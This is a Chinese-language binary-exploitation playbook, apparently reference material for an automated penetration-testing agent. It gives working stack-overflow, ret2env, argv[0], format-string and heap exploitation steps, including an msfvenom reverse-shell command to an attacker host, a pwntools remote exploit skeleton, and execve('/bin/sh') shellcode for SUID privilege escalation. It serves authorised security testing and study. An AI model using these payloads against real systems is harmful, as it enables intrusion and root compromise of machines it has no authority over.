# 二进制逆向与栈溢出调试手册 (Binary Analysis & Stack BOF Playbooks)
> 维护说明：本手册为 Aegis 通用战术参考，命令以本机 Kali 工具链实测为准；修改请同步 SKILL.md 索引与 docs/designs/60-常规渗透测试技能缺漏审计与参考库补全方案.md。

---

## 静态初筛与编译缓解机制审计 (Static Triage & Mitigations) <a id="static-triage"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 获得可疑或未知可执行二进制文件（如 ELF / PE）；
- 需要评估其安全防护措施（NX / ASLR / PIE / Canary）以确定后续利用可行性。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 基础属性与架构信息
file <BINARY_PATH>

# 2. 检查编译缓解机制 (NX, PIE, Stack Canary, RELRO)
pwn checksec <BINARY_PATH>

# 3. 提取 ASCII 与 UTF-16 宽字符字符串（防漏加密/隐藏凭据与路径）
strings -a -n 6 <BINARY_PATH> | head -n 80
strings -el -n 6 <BINARY_PATH>            # UTF-16LE 小端宽字符（常见于隐藏口令/提示）
strings -eb -n 6 <BINARY_PATH>            # UTF-16BE 大端宽字符
strings -a <BINARY_PATH> | grep -E "strcpy|gets|sprintf|system|exec|sh|bash"

# 4. 查看导入表与免交互 radare2 全节区字符串审计
objdump -t <BINARY_PATH> 2>/dev/null
readelf -s <BINARY_PATH> 2>/dev/null
timeout 30 r2 -q -c "aaa; izz" <BINARY_PATH> | head -n 120
```

### 3. 验证判据 (Oracle)
- **架构确认**：`file` 输出明确给出 `ELF 32-bit/64-bit`、`x86-64`/`Intel 80386`、`dynamically linked`/`statically linked`，且与目标运行环境一致，后续偏移宽度（4/8 字节）以此为准；
- **缓解机制可判**：`pwn checksec` 对 `NX / PIE / Stack Canary / RELRO` 四项均给出明确 enabled/disabled 状态，构成后续利用可行性判据（NX enabled ⇒ 栈上 shellcode 不可直接执行；PIE enabled ⇒ 需先泄露模块基址；Canary found ⇒ 需先泄露 canary；Full RELRO ⇒ GOT 只读）；
- **危险函数面**：`strings` 与 `objdump -t`/`readelf -s` 两路交叉命中 `gets|strcpy|sprintf|system` 等符号，且在反汇编调用点可见（仅字符串命中不算确认，须落到符号/调用点）；
- **stripped 交叉判据**：`objdump -t`/`readelf -s` 为空（stripped）时，改用 `nm -D <BINARY_PATH>` 与 `objdump -T <BINARY_PATH>` 取动态符号，仍可确认 `strcpy/gets/system` 等危险导入，不得因静态符号缺失判「无危险函数」；
- **字符串提取完备**：ASCII（`strings -a`）、UTF-16LE（`-el`）、UTF-16BE（`-eb`）三路都跑过；`r2 izz` 的输出节区清单与 `strings` 结果互为补充或包含关系，即可判定“宽字符/隐藏路径无遗漏”；
- **工具缺失时的替代判据**：无 `checksec` 则用 `readelf -l`（看 `GNU_STACK` 是否为 `RW`）与 `readelf -d`（看 `BIND_NOW`/`GNU_RELRO`）直接判定，结论中须标注判定来源。

### 4. 注意事项与限制
- 本环节 **只做静态**，严禁直接执行未知样本；需要动态验证时另起任务并在隔离环境进行；
- `pwn checksec` 依赖 pwntools，缺失时按上条替代路径取证，不得因命令不可用就默认“无防护”；
- `strings` 输出噪声极大：命中 `system`/`passwd` 一类字串只是线索，必须由符号表或反汇编交叉确认，禁止凭单条字符串断言漏洞成立；
- 静态结论只能定性为“候选攻击面”（例如“存在 `strcpy` 调用、输入长度未校验”），偏移与可利用性须交由 `gdb-offset` / `bof-exploit` 环节确认；
- `objdump`/`readelf` 对 PE（Windows 样本）无效，需改用 mingw 系工具或直接 `strings`/`file` 定性，并如实标注工具与平台限制；
- `strings`/`r2` 输出易刷屏，非交互环境建议重定向到文件再 `grep`/`head` 精准提取；
- **stripped ≠ packed**：strip 只删符号、代码完整；若 `readelf -h` 入口指向极小的 `.text` 而 `.rodata` 巨大，优先怀疑加壳（参考 packed-binaries 思路），此时 `strings` 阴性不得判「无凭据/无提示」；
- 下载或上传的样本必须落在本次运行 `work/` 目录内并记录哈希，禁止把可执行样本散落到宿主机 `/tmp`。

---

## GDB 批量调试与精准偏移测量 (Crash & Offset Discovery) <a id="gdb-offset"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标程序存在输入长度未校验导致的崩溃；
- 需要在自动化/非交互终端环境下快速定位控制流寄存器（EIP / RIP）覆盖偏移。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 生成模式字符串 (Pattern) 并保存为输入探针
python3 -c "from pwn import cyclic; print(cyclic(1000).decode('latin1'))" > /tmp/pattern.txt

# 2. 非交互式使用 GDB 批处理模式捕获崩溃与寄存器状态
gdb -batch -ex "r < /tmp/pattern.txt" -ex "info registers" <BINARY_PATH>

# 3. 根据崩溃时 EIP/RIP 的十六进制值反算精准偏移
# 例如崩溃时 EIP 为 0x6161616c:
python3 -c "from pwn import cyclic_find; print('Offset:', cyclic_find(0x6161616c))"
```

### 3. 验证判据 (Oracle)
- **控制流已被覆盖**：`gdb -batch -ex "r < /tmp/pattern.txt" -ex "info registers"` 回显里 `eip`/`rip` 的值为 cyclic 片段（如 `0x6161616c`、64 位下 `0x6161616161616161`），而非程序正常代码段地址；
- **偏移数值收敛**：`cyclic_find(0x6161616c)` 返回具体正整数（非 `-1`、非异常），即崩溃地址可在 pattern 中唯一定位；
- **偏移复验**：以该偏移构造 `b"A"*offset + p32(0x42424242)` 重新喂入，崩溃时 `eip` 精确等于 `0x42424242`（64 位则 `rip` 与栈上保存返回地址同时对齐），偏移即确认可用；
- **崩溃信号归因**：`rc=139`（SIGSEGV）且 fault 地址等于 payload 内植入的值 ⇒ 栈溢出可控；若 `rc=134`（SIGABRT）则为 glibc/stack canary 检测命中，应转 canary 泄露或堆方向，不能继续按偏移覆盖处理。

### 4. 注意事项与限制
- 送进目标的必须与 pattern 字节完全一致：`r < /tmp/pattern.txt` 走 stdin，而网络 `recv`/`argv` 路径可能截断或在尾部追加换行，输入通道不一致会让 `cyclic_find` 直接返回 `-1`（假“无偏移”结论）；
- 程序若开启了 stdin 长度限制或读入 `\x00`/`\x0a` 截断，pattern 尾部将丢失，应改用不含坏字符的编码 pattern 或定向小范围二分定位；
- 64 位下 `rip` 可能被截断为 6 字节（非规范地址），此时应 `x/8gx $rsp` 观察栈上保存的返回地址取值，而不是只看 `rip`；
- gdb 内运行会改变栈布局（环境变量数量、`LD_PRELOAD`、`ASLR`），偏移与真实触发环境可能有偏差，必要时用 `set disable-randomization off` 或在目标环境复验；
- 无 pwntools 时可用 `gdb -batch ... | grep -Ei 'eip|rip'` 取十六进制，再按每 4/8 字节一组手工（或 `msf-pattern_offset`）反算偏移，不要因库缺失就中止测量；
- 崩溃不等于可利用：必须回到 `static-triage` 的 NX/PIE/Canary/RELRO 结论综合判定后续路径；
- pattern 与探针文件应落在本次运行 `work/` 目录并复用，避免在宿主机反复生成大文件。

---

## GDB 批处理与自动化脚本 (GDB Scripting) <a id="gdb-scripting"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 需跟踪程序关键函数调用，自动打印参数、返回值或内存变量，无需人工交互下断点。

### 2. 标准排查作业流 (SOP)
```bash
# 编写自动化断点探测脚本
cat << 'EOF' > /tmp/trace.py
import gdb

class TraceBP(gdb.Breakpoint):
    def stop(self):
        # 读取寄存器或内存（例如 x86 的 esp/eax，或 x86_64 的 rdi）
        rdi = int(gdb.parse_and_eval("$rdi")) if "$rdi" in gdb.execute("info registers", to_string=True) else int(gdb.parse_and_eval("$esp"))
        try:
            mem = gdb.inferiors()[0].read_memory(rdi, 32).tobytes()
            print(f"[AEGIS-TRACE] Memory at input: {mem}")
        except Exception as e:
            print(f"[AEGIS-TRACE] Read error: {e}")
        return False  # 不中断执行，仅记录回显

TraceBP("main")
gdb.execute("run")
EOF

# 非交互静默批处理执行
gdb -batch -x /tmp/trace.py <BINARY_PATH>
```

### 3. 验证判据 (Oracle)
- **脚本被正确加载**：`gdb -batch -x /tmp/trace.py` 正常退出（无 Python `Traceback`/`SyntaxError`），且回显出现 `[AEGIS-TRACE]` 自定义标记行 ⇒ 脚本已由 gdb 解释并命中 `TraceBP("main")` 断点；
- **断点真实命中**：`[AEGIS-TRACE] Memory at input:` 打印的 32 字节与喂给程序的输入一致（如全 `0x41`/与探针前缀相同）⇒ 说明该寄存器确实指向用户输入缓冲区，寄存器选择（`$rdi` 或 `$esp`）正确；
- **异常可按因归置**：出现 `[AEGIS-TRACE] Read error:` 表示寄存器非有效指针（典型为 32 位程序误读 `$rdi`），属寄存器选择错误而非断点失败，应换 `$esp`/`$eax` 重跑；
- **执行未被阻断**：`stop()` 返回 `False`，故程序完整跑到结束（正常退出码/正常输出），证明脚本是“只观测不干预”。

### 4. 注意事项与限制
- heredoc 必须用 `<< 'EOF'` 单引号形式，否则 `$rdi`/`$esp` 会被宿主机 shell 先行展开成空串，脚本静默失效；
- **禁止在 `stop()` 内调 `gdb.execute("continue")`**：会重入/死锁，自动放行应 `return False`（现有模板正确，勿改坏）；
- `$rdi` 只在函数**首指令**有效，断点落在函数中部时参数已变，须下在目标函数第一条指令或改用 ABI 参数位置读取；
- GDB 8/9/10 的 Python API 有差异，脚本必须在目标 gdb 版本试跑（`gdb --version`），换环境后先做一次最小验证；
- 现有脚本判断 32/64 位靠 `"$rdi" in info registers` 输出匹配，属权宜写法：更稳妥的做法是先 `show architecture` 或读 `gdb.selected_inferior().architecture()` 再决定寄存器名；
- 断点用符号名 `main` 依赖未 strip 的符号表；若 `static-triage` 的 `objdump -t`/`readelf -s` 显示 stripped，应改用地址断点 `*0x...` 或在已知调用点下断；
- `read_memory` 对非法地址会抛 `gdb.MemoryError`，必须保留 `try/except` 包裹，否则脚本中断且丢失全部观测输出；
- `return False` 意味着不中断，若断点命中频繁（循环内）会刷屏并拖慢批处理，此时应加命中计数上限或改用 `gdb.execute("commands")` 只打首次；
- 自动化脚本仅做观测取证，不得修改目标内存/寄存器或写盘；脚本与探针文件落在本次运行 `work/` 目录，`-x` 引用绝对路径即可。

---

## 坏字符排查与利用原型构建 (Badchars & Exploit Skeleton) <a id="bof-exploit"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 已确定溢出偏移，需探测被输入函数截断的字节（如 `\x00`, `\x0a`, `\x0d`）；
- 查找无 ASLR/PIE 的跳转指令（如 `JMP ESP` 或 ROP Gadgets）。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 查找模块内的静态跳转跳板 (JMP ESP / CALL ESP)
ROPgadget --binary <BINARY_PATH> --only "jmp|call" | grep -i "esp"

# 2. 生成排除坏字符的通用 Shellcode (例如排除空字节与回车换行)
# 必须带 -b '\x00\x0a\x0d'，防止被 strcpy / recv 截断导致控制流失效
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LPORT> -b '\x00\x0a\x0d' -f python -v shellcode
# 或在纯本地执行场景生成 execve("/bin/sh") Shellcode (排查坏字符)
msfvenom -p linux/x86/exec CMD=/bin/sh -b '\x00\x0a\x0d' -f python -v shellcode

# 3. 构造通用 pwntools 脚本骨架 (本地与远程通用验证)
```

```python
#!/usr/bin/env python3
import sys
from pwn import *

# 目标配置
target_host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
target_port = int(sys.argv[2]) if len(sys.argv) > 2 else 9999

offset = 524               # 经 GDB 计算的实际偏移
ret_addr = p32(0x08041234) # 经 ROPgadget 定位的 JMP ESP 地址
nop_sled = b"\x90" * 32    # 滑行区，容纳执行初期的堆栈微调
# 注意：shellcode 必须确保不包含 \x00, \x0a, \x0d 等坏字符
shellcode = b"..."         # 经 msfvenom -b 过滤生成的指令

payload = b"A" * offset + ret_addr + nop_sled + shellcode

io = remote(target_host, target_port)
io.sendline(payload)
io.interactive()
```

### 3. 验证判据 (Oracle)
- **Gadget 可用**：`ROPgadget --binary <BINARY_PATH> --only "jmp|call" | grep -i "esp"` 命中 `JMP ESP`/`CALL ESP`，且地址取自无 ASLR/PIE 的静态模块；32 位用 `p32()`、64 位用 `p64()` 写入 `ret_addr`，宽度不一致则覆盖点错位；
- **坏字符已排除**：`msfvenom ... -b '\x00\x0a\x0d'` 生成的 `shellcode` 中不再含 `\x00`/`\x0a`/`\x0d`，且组装的 `payload`（`padding + ret_addr + nop_sled + shellcode`）在输入通道中未被截断；
- **控制流已被劫持**：`io.sendline(payload)` 后目标未按原逻辑正常退出，本地复现时崩溃/跳转点落到 `ret_addr`（示例 `0x08041234`）或进入 `nop_sled`，而非停留在原程序代码路径；
- **代码执行回显**：`io.interactive()` 进入交互后命令有正常回显；若用 `linux/x86/shell_reverse_tcp`，攻击机 `LPORT` 收到回连且 `id`/`whoami` 回显目标身份；若用 `linux/x86/exec CMD=/bin/sh`，目标进程直接得到可交互 shell。

### 4. 注意事项与限制
- `offset` 必须由 GDB 实测（示例 `524` 仅为占位），不同目标与输入通道的偏移不同，禁止照抄模板；
- `ret_addr` 示例 `0x08041234` 依赖无 ASLR/PIE 的静态地址；PIE/ASLR 开启时硬编码地址必然失败，须先泄露模块基址，不能因模板能跑就默认可打远程；
- shellcode 与目标架构绑定：模板为 `linux/x86` + `p32`；64 位目标必须换 x86_64 shellcode 与 `p64`，否则指令无法解码执行；
- `-b '\x00\x0a\x0d'` 只过滤 msfvenom 输出，`ret_addr`、`nop_sled` 与填充字节中的坏字符仍须人工复检；被 `strcpy`/`recv` 截断时典型表现为 payload 变短、覆盖不到 `ret_addr`；
- `sendline()` 会在 payload 末尾追加换行；若目标按行读取并在换行处截断或限制长度，尾部 shellcode 可能缺失，须确认追加字节不破坏覆盖布局；先用默认 `127.0.0.1:9999` 本地复验，通过后再改远程 `target_host`/`target_port`；
- 反向 Shell 仅限授权靶场，验证完成后关闭监听进程并清理生成的 shellcode 与探针文件。

---

## 微型栈溢出与环境变量 Shellcode 注入 (Ret2Env / Environment Variable Injection) <a id="ret2env"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标 SUID 二进制存在栈溢出漏洞，但可用缓冲区极小（例如小于 30 字节，仅能容纳覆盖 saved EBP/EIP 或函数指针），无法在栈缓冲区直接塞入 50~100 字节的完整 Shellcode；
- 目标为 Linux x86/x86_64 环境且未开启完整地址随机化，或可通过环境变量传递大容量 NOP+Shellcode。

### 2. 标准排查作业流 (SOP)
```bash
# 1. 将 NOP 滑块与 Shellcode 注入到系统环境变量
export EGG=$(python3 -c 'import sys; sys.stdout.buffer.write(b"\x90" * 100 + b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\xb0\x0b\xcd\x80")')

# 2. 计算或测算环境变量在目标栈上的绝对地址
# 用 write 工具把下列源码落盘为 work/getenvaddr.c（禁止 bash 内大段 heredoc），再编译：
```

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(int argc, char *argv[]) {
    char *ptr;
    if(argc < 3) {
        printf("Usage: %s <environment variable> <target program>\n", argv[0]);
        exit(0);
    }
    ptr = getenv(argv[1]);
    ptr += (strlen(argv[0]) - strlen(argv[2])) * 2;
    printf("%s will be at %p\n", argv[1], ptr);
    return 0;
}
```

```bash
gcc -m32 work/getenvaddr.c -o work/getenvaddr 2>/dev/null || gcc work/getenvaddr.c -o work/getenvaddr
work/getenvaddr EGG <TARGET_BINARY_PATH>

# 3. 构造微型溢出 Payload
# 仅需：[PADDING 覆盖至 EIP 或函数指针] + [小端序环境变量地址]
# 触发目标程序执行，精准跳转至环境变量滑行区
```

### 3. 验证判据 (Oracle)
- 执行提权程序后，控制流跳转至环境变量中的 NOP+Shellcode，即刻获得 `euid=0(root)` 或 `uid=0(root)` 的特权 Shell。

### 4. 注意事项与限制
- 环境变量地址必须在与触发完全相同的一次会话中测量：`export EGG=...` 后用 `work/getenvaddr EGG <TARGET_BINARY_PATH>` 计算，换 shell、改变环境变量数量或工作目录都会移动栈布局，旧地址立即失效；
- `getenvaddr` 的 `(strlen(argv[0]) - strlen(argv[2])) * 2` 修正项依赖程序名长度，必须用与真实触发一致的调用路径（绝对路径/相对路径）复算，否则跳转地址存在偏移；
- 编译位数必须与目标一致：32 位目标用 `gcc -m32`，64 位用 `gcc`；`-m32` 失败回退到默认 `gcc` 时可能得到 64 位工具，地址宽度与 payload 的字节数需同步调整；
- 注入的 NOP+Shellcode 不能含 `\x00`/`\x0a`/`\x0d` 等坏字符，否则会在环境变量或输入拷贝阶段被截断；示例 `execve("/bin/sh")` 已避开空字节，替换自定义 shellcode 后必须重新排查；
- 该路径依赖无 ASLR/可预测的栈地址：若目标开启完整地址随机化且无法泄露/爆破，`getenvaddr` 的测量值不可复现，不能把单次成功当作稳定提权结论；
- 若目标程序或启动方式清理、重写了环境变量，`EGG` 不会进入目标进程，须在真实触发环境中复测地址，不能仅凭本地 `getenvaddr` 输出下结论。

---

## 调用者控制 argv[0] 自定义传参突破 (Arbitrary argv[0] Control via execve) <a id="argv0-control"></a>
`[ExpeL Confidence: 3 | Hits: 1]`

### 1. 适用场景
- 目标程序存在代码设计失误（如 `main` 函数传参下标错位，将 `argv[0]` 即程序自身名当作参数传入受害缓冲区）；
- 在常规交互式 Shell 中直接执行程序时，`argv[0]` 表现为固定文件名（如 `./program`），易被误判为“参数不可控”。

### 2. 标准排查作业流 (SOP)
在 Unix/Linux 系统中，可执行文件名与传入进程的 `argv[0]` 是完全解耦的，调用者在执行 `execve` 系统调用时可传入任意自定义的 `argv[0]` 字符串。

```python
# 1. 使用 Python 的 os.execv / os.execve 直接自定义 argv[0]
import os

# 目标二进制文件绝对路径
binary_path = "/path/to/target_binary"

# 构造注入给 argv[0] 的恶意溢出载荷 (例如 14 字节填充 + 目标跳转地址)
target_addr = 0xbffff5c0  # 环境变量或 Gadget 地址
payload_argv0 = b"A" * 14 + target_addr.to_bytes(4, byteorder='little')

# argv 列表中的第 0 项即为传递给程序的 argv[0]
argv_list = [payload_argv0, b"dummy_arg1", b"dummy_arg2"]

# 执行并替换当前进程镜像，完全控制 argv[0] 输入点
os.execv(binary_path, argv_list)
```

```bash
# 2. 或在 Bash 中使用内建指令 exec -a 传参
exec -a "$(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*14 + b"\xc0\xf5\xff\xbf")')" /path/to/target_binary "arg1"
```

### 3. 验证判据 (Oracle)
- GDB 调试或实际执行中，目标程序的内部缓冲区成功接收来自自定义 `argv[0]` 的长 Payload 并触发内存覆盖，而非固定程序名字符串。

### 4. 注意事项与限制
- `argv[0]` 可控只对直接 `os.execv`/`os.execve` 或 Bash `exec -a` 调用成立；常规交互式 Shell 中 `./program`、`bash program` 仍是固定程序名，不能据此判断参数不可控；
- Python `os.execv` 与 Bash `exec -a` 都会替换当前进程镜像，后续代码不会执行；测试必须在独立子进程/独立脚本中进行，避免把当前会话 shell 自身替换掉；
- argv 列表第 0 项必须是字节串，`payload_argv0` 的填充长度（示例 `14` 字节）与跳转地址（示例 `0xbffff5c0`）都依赖目标实测偏移与栈布局，禁止照抄；
- 地址必须按小端序写入（示例 `to_bytes(4, 'little')` 与 `b"\xc0\xf5\xff\xbf"` 均为 32 位小端）；目标为 64 位或开启 ASLR/PIE 时需重新测量地址并调整宽度；
- Bash 示例通过命令替换 `$(...)` 传递二进制，payload 若含 `\x00` 会被截断、末尾换行也会被剥离，无法原样进入 `argv[0]`，此类场景应改用 Python `os.execv` 的字节串路径；
- 验证以 §3 为准：必须观察到目标内部缓冲区接收到自定义 `argv[0]` 的长 Payload 并触发内存覆盖；仅 `argv[0]` 显示变化而程序未发生覆盖，说明目标未把 `argv[0]` 当参数使用，应停止该方向。

---

## 格式化字符串漏洞 (Format String) <a id="format-string"></a>
`[ExpeL Confidence: 2 | Hits: 0]`

### 1. 适用场景
- 反汇编中 `printf(buf)` / `fprintf(fp, buf)` / `syslog(...buf)` **只有一个参数**，格式串由用户控制；
- 输入 `%x`/`%p`/`%s` 后回显异常（泄露栈内容、输出变长、崩溃）。

### 2. 标准排查作业流 (SOP)

```bash
checksec --file=./<BIN>
objdump -d -M intel ./<BIN> | grep -B2 -A2 'call.*<printf@plt>'
strings -a ./<BIN> | grep -E '%[0-9]*\$?(x|p|s|n)' | head

# 找参数偏移：标记 0x41414141 出现在第几个 %p
./<BIN> 'AAAA.%p.%p.%p.%p.%p.%p.%p.%p.%p.%p'
# 或 32 位下用 %x 序列；命中后改用直接参数访问 %k$p
```

```python
from pwn import *
context.binary = elf = ELF('./<BIN>')
p = process('./<BIN>')
p.sendline(b'AAAA' + b'.%p' * 12)          # 找到标记所在偏移 k
p.recvuntil(b'AAAA')
# 读：payload = p64(addr) + f'%{k}$s'.encode()
# 写：把 printf@got 改成 system@plt（非 Full RELRO 时）
payload = fmtstr_payload(k, {elf.got['printf']: elf.plt['system']}, write_size='short')
p.sendline(payload)
p.sendline(b'id')                          # 下一次 printf("id") 变成 system("id")
```

### 3. 验证判据 (Oracle)
- `%k$p` 返回 `0x41414141`（自己的标记）→ 确认参数偏移可控；
- 改写 GOT/返回地址后，原本的 `printf`/函数调用变成命令执行回显。

### 4. 注意事项与限制
- `Full RELRO` 时 GOT 只读 → 改栈返回地址、`.fini_array` 或 `__free_hook`（glibc ≤2.33）；
- PIE 开启时需先泄露模块基址；64 位下 `%n` 一次写 8 字节，通常用 `%hn` 分段写；
- 写操作一次成型，失败即崩溃服务：**必须本地先验证**，再打远程；
- 与栈溢出并存时优先栈溢出（原语更直接、预算更可控）。

---

## 堆溢出与 glibc 分配器原语 (Heap Overflow) <a id="heap-overflow"></a>
`[ExpeL Confidence: 2 | Hits: 2]`

### 1. 适用场景
- 超长输入触发 `SIGABRT`（RC=134）而非 `SIGSEGV`（RC=139），或反汇编呈 `malloc → 写入 → free` 模式；
- 程序处理消息/记录/上传内容等可变长数据，且长度校验缺失。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 确认堆溢出特征：134 = glibc 检测到堆元数据损坏并 abort；139 = 越界访存
# 注意：134 亦可为 stack canary 命中——须看 stderr 是否含 "stack smashing detected" 及 gdb bt 是否落在 malloc/free，再定性堆方向
for n in 64 256 512 1024 2048 4096; do
  python3 -c "print('A'*$n)" | timeout 5 ./<BIN> >/dev/null 2>&1; echo "len=$n rc=$?"
done

# 2) 环境信息（决定可用原语）
ldd --version | head -2
strings -a /lib/x86_64-linux-gnu/libc.so.6 | grep -m1 'GNU C Library'
checksec --file=./<BIN>

# 3) 本地分析：关闭 tcache / 开启 malloc 检查做对照
MALLOC_CHECK_=3 GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./<BIN>
gdb -q -batch -ex 'run < /tmp/payload' -ex 'bt' -ex 'info proc mappings' ./<BIN>
```

原语选择（按 glibc 版本）：

| glibc | 可用目标 | 说明 |
| :--- | :--- | :--- |
| <2.26 | fastbin dup / unsafe unlink / House of Force | 无 tcache，元数据校验较弱 |
| 2.26–2.31 | tcache poisoning + `__free_hook`/`__malloc_hook` | 无 safe-linking，改 fd 即可 |
| 2.32–2.33 | tcache poisoning（需 heap 泄露解 safe-linking）+ hooks | `PROTECT_PTR = (pos>>12) ^ ptr` |
| ≥2.34 | 无 hooks，转 FSOP（`_IO_FILE` vtable）/ `exit_funcs` | 需 libc 基址，布局复杂 |

tcache poisoning 的最小前提：溢出能覆盖**已 free chunk 的 fd**（或存在 UAF）；流程为「free 一个同 size chunk → 改其 fd 指向目标 → malloc 两次 → 第二次返回目标并写入」。

### 3. 验证判据 (Oracle)
- 识别：同一输入在阈值前后 RC 由 `0/139` 变为 `134`，且 stderr 无 `stack smashing detected`、gdb `bt` 落在 `malloc/free`；
- 利用：控制返回地址/函数指针后执行 `id`，或读出目标文件。

### 4. 注意事项与限制
- **预算与止损（10 分钟硬约束）**：先做识别与证据固定（崩溃信号、malloc/free 调用、libc 版本），再谈利用；若 10 分钟内拿不到 libc/heap 泄露，或目标 glibc ≥2.34 且无现成 FSOP 链，**立即停止并登记**「堆溢出已确认、利用未完成」；
- 严禁盲试偏移与全量 gadget；存在栈溢出路径时优先栈溢出（成本低一个数量级）；
- **调试四先验（参考 Debugging Heap Exploits）**：① 先验 libc/heap 基址——计算基址须对照 `/proc/<PID>/maps` 并满足页对齐（`& 0xfff == 0`），无基址不进入写原语；② 用实测指针验证分配布局（打印 malloc 返回地址、`x/8gx` 看 chunk 头），不凭理论偏移；③ `strace -f` 看 `brk/mmap/munmap` 与 abort 触发点，定位崩溃 syscall；④ 远程/管道环境用 `socat`/pty 保持 stdin/stdout，shell 拿不到回显时先查连接是否被脚本提前关闭。
